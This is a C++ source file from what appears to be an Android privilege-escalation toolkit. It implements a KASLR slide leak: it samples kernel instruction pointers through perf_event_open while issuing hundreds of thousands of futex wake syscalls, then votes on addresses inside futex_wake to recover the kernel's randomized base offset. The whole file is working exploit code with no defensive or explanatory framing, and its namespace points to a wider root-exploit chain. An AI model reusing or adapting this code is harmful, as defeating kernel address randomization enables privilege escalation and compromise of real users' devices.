#include "route/sigreturn/kaslr_slide.h"

#if defined(__ANDROID__)
#include "common.h"

#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

#include <linux/futex.h>
#include <linux/perf_event.h>

#include <array>
#include <cstring>

using namespace lsprivilege::route::sigreturn;
#endif

namespace lsprivilege::route::sigreturn {
#if defined(__ANDROID__)

    namespace {
        constexpr std::size_t kSamplePages = 8;
        constexpr std::int32_t kMinVotes = 2;

        struct Candidate final {
            std::uintptr_t slide = 0;
            std::int32_t votes = 0;
        };

        constexpr std::size_t kCandidateSlots = 16;

        bool parse_samples(char *data, std::size_t data_size, std::uint64_t head,
                           std::uint64_t tail, std::uintptr_t base,
                           const SlideLeakConfig &config,
                           Candidate *best) noexcept {
            const std::uint64_t align_mask = config.kaslr_align - 1;
            std::array<Candidate, kCandidateSlots> candidates{};
            std::size_t candidate_count = 0;
            char *p = data + (tail & (data_size - 1));
            const std::uint64_t used = head - tail > data_size ? data_size : head - tail;
            char *end = p + used;
            std::int32_t samples = 0;
            while (p + sizeof(perf_event_header) <= end) {
                auto *header = reinterpret_cast<perf_event_header *>(p);
                if (header->size < sizeof(*header) || p + header->size > end) break;
                if (header->type == PERF_RECORD_SAMPLE &&
                    header->size >= sizeof(*header) + sizeof(std::uint64_t)) {
                    std::uint64_t ip = 0;
                    std::memcpy(&ip, p + sizeof(*header), sizeof(ip));
                    samples++;
                    const std::uint64_t function_base =
                            base + config.futex_wake_off;
                    if (function_base >= base && ip >= function_base) {
                        const std::uint64_t delta = ip - function_base;
                        if ((delta & align_mask) < config.futex_wake_size) {
                            const std::uintptr_t slide =
                                    static_cast<std::uintptr_t>(delta & ~align_mask);
                            bool found = false;
                            for (std::size_t i = 0; i < candidate_count; i++) {
                                if (candidates[i].slide == slide) {
                                    candidates[i].votes++;
                                    found = true;
                                    break;
                                }
                            }
                            if (!found && candidate_count < candidates.size()) {
                                candidates[candidate_count++] = Candidate{slide, 1};
                            }
                        }
                    }
                }
                p += header->size;
            }
            Candidate winner{};
            bool ambiguous = false;
            for (std::size_t i = 0; i < candidate_count; i++) {
                if (candidates[i].votes > winner.votes) {
                    winner = candidates[i];
                    ambiguous = false;
                } else if (candidates[i].votes == winner.votes &&
                           candidates[i].votes > 0) {
                    ambiguous = true;
                }
            }
            if (winner.votes >= kMinVotes && !ambiguous) {
                *best = winner;
            }
            return samples > 0;
        }
    } // namespace

    std::optional<std::uintptr_t> leak_kaslr_slide(
        const SlideLeakConfig &config) noexcept {
        if (config.image_text_base == 0 || config.futex_wake_off == 0 ||
            config.futex_wake_size == 0 || config.kaslr_align < 2 ||
            (config.kaslr_align & (config.kaslr_align - 1)) != 0) {
            return std::nullopt;
        }
        perf_event_attr attr{};
        attr.type = PERF_TYPE_SOFTWARE;
        attr.size = sizeof(attr);
        attr.config = PERF_COUNT_SW_CPU_CLOCK;
        attr.sample_period = 1000;
        attr.sample_type = PERF_SAMPLE_IP;
        attr.disabled = 1;
        attr.exclude_user = 1;
        attr.exclude_kernel = 0;
        const std::int32_t fd = static_cast<std::int32_t>(
            syscall(__NR_perf_event_open, &attr, 0, -1, -1, PERF_FLAG_FD_CLOEXEC));
        if (fd < 0) {
            pr_warning("slide perf open errno=%d\n", errno);
            return std::nullopt;
        }
        pr_info("slide perf open fd=%d\n", fd);
        const long page = sysconf(_SC_PAGESIZE);
        if (page <= 0) {
            close(fd);
            return std::nullopt;
        }
        const std::size_t map_size = static_cast<std::size_t>(page) * 9;
        void *mapped = mmap(nullptr, map_size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
        if (mapped == MAP_FAILED) {
            close(fd);
            return std::nullopt;
        }
        auto *meta = static_cast<perf_event_mmap_page *>(mapped);
        char *data = static_cast<char *>(mapped) + page;
        const std::size_t data_size = static_cast<std::size_t>(page) * kSamplePages;
        ioctl(fd, PERF_EVENT_IOC_RESET, 0);
        ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
        std::uint32_t futex_word = 0;
        for (std::int32_t i = 0; i < 300000; i++) {
            (void) syscall(__NR_futex, &futex_word, FUTEX_WAKE_PRIVATE, 1,
                           nullptr, nullptr, 0);
        }
        ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
        pr_info("slide perf hammer done\n");
        const std::uint64_t head = meta->data_head;
        __sync_synchronize();
        const std::uint64_t tail = meta->data_tail;
        Candidate best{};
        const bool sampled = parse_samples(data, data_size, head, tail,
                                           config.image_text_base, config, &best);
        munmap(mapped, map_size);
        close(fd);
        pr_info("slide perf samples=%d votes=%d slide=%016zx\n", sampled ? 1 : 0,
                best.votes, static_cast<std::size_t>(best.slide));
        if (!sampled || best.votes < kMinVotes) return std::nullopt;
        return best.slide;
    }
#else
    std::optional<std::uintptr_t> leak_kaslr_slide(
        const SlideLeakConfig &config) noexcept {
        (void) config;
        return std::nullopt;
    }
#endif
} // namespace lsprivilege::route::sigreturn
